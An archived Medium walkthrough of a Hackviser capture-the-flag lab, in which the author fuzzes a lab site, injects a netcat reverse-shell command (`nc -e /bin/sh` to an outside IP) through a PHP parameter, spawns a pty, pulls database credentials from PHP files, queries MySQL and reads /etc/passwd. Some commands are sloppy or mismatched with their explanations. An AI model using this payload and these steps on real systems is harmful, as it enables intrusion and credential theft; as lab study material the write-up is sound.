# Freelancer Scienario | Hackviser CWSExpert

- **Source URL:** https://medium.com/@yossefmohamedsalah2001/freelancer-scienario-hackviser-cwsexpert-6bd72c96a9ad?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251021041834/https://medium.com/@yossefmohamedsalah2001/freelancer-scienario-hackviser-cwsexpert-6bd72c96a9ad
- **Fetched:** 2026-12-19
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/11293 (id 11293)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Freelancer Scienario | Hackviser CWSExpert

Hello again, my friends, to a new scenario in Hackviser Labs

Let's start now 👏

First Question:

===================

We visit the target domain [williamtaylor.hv](http://williamtaylor.hv)

we want know what is this

William, as a freelance developer, showcases his completed projects and tasks in his portfolio. Your company is considering working with William; however, before initiating the collaboration, you want to ensure that the developer is reliable and writes secure code.

ok, let's gather this target and get all pages in this domain first

ok, we will use a famous tool, ffuf, to enumerate and fuzzing probabilities in target files, directories

lets start

`ffuf -u http://targe.com/FUZZ -w /path/to/seclist/common.txt`
ok for cheating. I marked the result we will get 301 status code,it'ss abouto to move permanently this site to a new

ok let's go to

and file text

Question 2

====================

Once I see the xxxx searching File, let's begin to check it

Once I see PHP files it make me think about the internal server that make me sence about that we should to know the algorithm in website

```
server (combo)
sites ==> HTML, CSS for front user handler UI
php,js,asp  ==> make more different to us its can we say thats back end and we focusing on this
thanks lets continue
```
ok lets start to know about

We will make a reverse shell

A **reverse shell** is a type of shell connection used mainly in **hacking or penetration testing** to gain remote access to a target machine.

ok, let's payload that

ok this step I want to prefer burpsuite its stable and describe easy way

go to Proxy / history and intercept this page to get all request header and body contents

change variable value to reverse hill shell

intercept injection payload

`command=nc+-e+/bin/sh+10.8.41.40+4444`
Refrences

[https://gtfobins.github.io/gtfobins/nc/](https://gtfobins.github.io/gtfobins/nc/)

and open that in an interactive shell

An **interactive shell** is a shell session where you get a full, live terminal on the remote/system side — you can run commands, use job control (Ctrl-C, Ctrl-Z), edit lines, run interactive programs (vim, top), and get proper terminal behavior (TTY).

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
which python3
```
ok, now we can get the labs

now if we search in files PHP to get contexts and info about victims

like ……… .PHP we get critical info like a credenials of account user like

*William*, ok, get it dffffff.

Thats nice now connect using MySQL function tool and connect data we can see more and more fingerprints

ok now

```
show databases;
use database_name;
show tables;
select * from table_name;
```
ok the question say what is full name of highest amount cash get William from customer ok

Then we see the three columns + index

`id     name      email      and  earning`
Here is the answer

Question 4

====================

`MariaDB [mysql]> exit`
now we know the folder user its created when he have account on machine for example :

ok let know how to get that

## Step 1 — Find user home folders

Explain: check `/home` to see which user directories exist.

Command:

`cd /`
## Step 2 — Confirm the user exists in system accounts

Explain: verify the user has an entry in `/etc/passwd`.

Commands:

```
cat /etc/passwd
```
## Step 3 — Change into the user home (use absolute path)

Explain: use absolute path so you don’t get the “No such file or directory” error.

Command:

```
cd /home/william
pwd
```
## Step 4 — List files (show dotfiles and permissions)

Explain: inspect dotfiles to see what config files the user has.

Command:

```
ls -lah
cat targetfile = .gitconfig
```
## Step 5— Read Git identity from `.gitconfig`

Explain: show the Git configuration which reveals user name/email used for commits.

Command:

`cat .gitconfig`
That's an easy answer

ok, and question 4 of the lab will be coming soon

Thanks and goodbye 🙋♂️
